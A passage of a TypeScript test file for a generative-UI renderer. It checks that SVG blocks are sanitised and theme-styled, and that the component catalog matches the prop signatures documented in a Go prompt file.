      '  <rect id="outer-box" x="10" y="10" width="280" height="100" rx="10" fill="var(--card)" stroke="var(--border-hairline)"/>',
      '  <line id="x-axis" x1="20" y1="90" x2="270" y2="90" class="axis"/>',
      '  <text id="bare-title" x="24" y="34">Architecture</text>',
      '  <text id="sub-note" x="24" y="54" class="sub">Caption</text>',
      '</svg>',
    ].join('\n')
    const styledSpec = [
      '{"op":"add","path":"/root","value":"s2"}',
      `{"op":"add","path":"/elements/s2","value":{"type":"Svg","props":{"framed":true,"code":${JSON.stringify(styledSvg)}},"children":[]}}`,
    ].join('\n')
    const { host: host2, cleanup: cleanup2 } = mountGenerativeUiBlock(styledSpec)
    await nextTick()
    await nextTick()

    expect(host2.querySelectorAll('style').length).toBe(0)
    expect(host2.querySelectorAll('[data-slot="surface-card"]').length).toBe(1)
    expect(host2.innerHTML).not.toContain('evil.example')
    expect(host2.querySelector('rect[id$="-outer-box"]')?.getAttribute('fill')).toBe('none')
    expect(host2.querySelector('line[id$="-x-axis"]')?.getAttribute('style')).toContain('stroke: var(--muted-foreground)')
    expect(host2.querySelector('text[id$="-bare-title"]')?.getAttribute('fill')).toBe('var(--foreground)')
    expect(host2.querySelector('text[id$="-sub-note"]')?.getAttribute('style')).toContain('fill: var(--muted-foreground)')
    cleanup2()
  })
})

describe('Catalog ↔ Go prompt contract alignment', () => {
  it('maintains exact component, action, and prop-signature parity with generative_ui.md', () => {
    const promptPath = resolve(
      __dirname,
      '../../../../../internal/agent/tool/prompts/generative_ui.md',
    )
    const goPrompt = readFileSync(promptPath, 'utf8')

    for (const componentName of generativeUiCatalog.componentNames) {
      expect(goPrompt).toContain(`- \`${componentName}\`:`)
    }
    for (const actionName of generativeUiCatalog.actionNames) {
      expect(goPrompt).toContain(`- \`${actionName}\`:`)
    }

    const catalogComponents = generativeUiCatalog.data.components as Record<
      string,
      { props: { shape: Record<string, { isOptional: () => boolean, safeParse: (v: unknown) => { success: boolean } }> } }
    >

    expect(catalogComponents.Metric?.props.shape.framed).toBeUndefined()
    expect(catalogComponents.Metric?.props.shape.bordered).toBeUndefined()
    expect(catalogComponents.Accordion?.props.shape.defaultValue?.safeParse('a1').success).toBe(true)
    expect(catalogComponents.Accordion?.props.shape.defaultValue?.safeParse(['a1', 'a2']).success).toBe(true)

    const componentsSection = goPrompt.split('### Available components')[1]?.split('### Available actions')[0] ?? ''
    const componentLines = [...componentsSection.matchAll(/^- `([A-Za-z0-9_]+)`: `(\{[^`]+\})`/gm)]
    expect(componentLines.length).toBe(generativeUiCatalog.componentNames.length)

    for (const match of componentLines) {
      const compName = match[1]!
      const signature = match[2]!
      const zodShape = catalogComponents[compName]?.props.shape
      expect(zodShape, `Missing catalog component ${compName}`).toBeDefined()

      const docProps = parseTopLevelTypeKeys(signature)
      const docKeyNames = docProps.map(p => p.name).sort()
      const catalogKeyNames = Object.keys(zodShape!).sort()
      expect(docKeyNames, `Prop key mismatch on ${compName}`).toEqual(catalogKeyNames)

      for (const docProp of docProps) {
        const zodField = zodShape![docProp.name]!
        expect(
          zodField.isOptional(),
          `Optionality mismatch on ${compName}.${docProp.name}`,
        ).toBe(docProp.optional)
      }
    }
  })
})
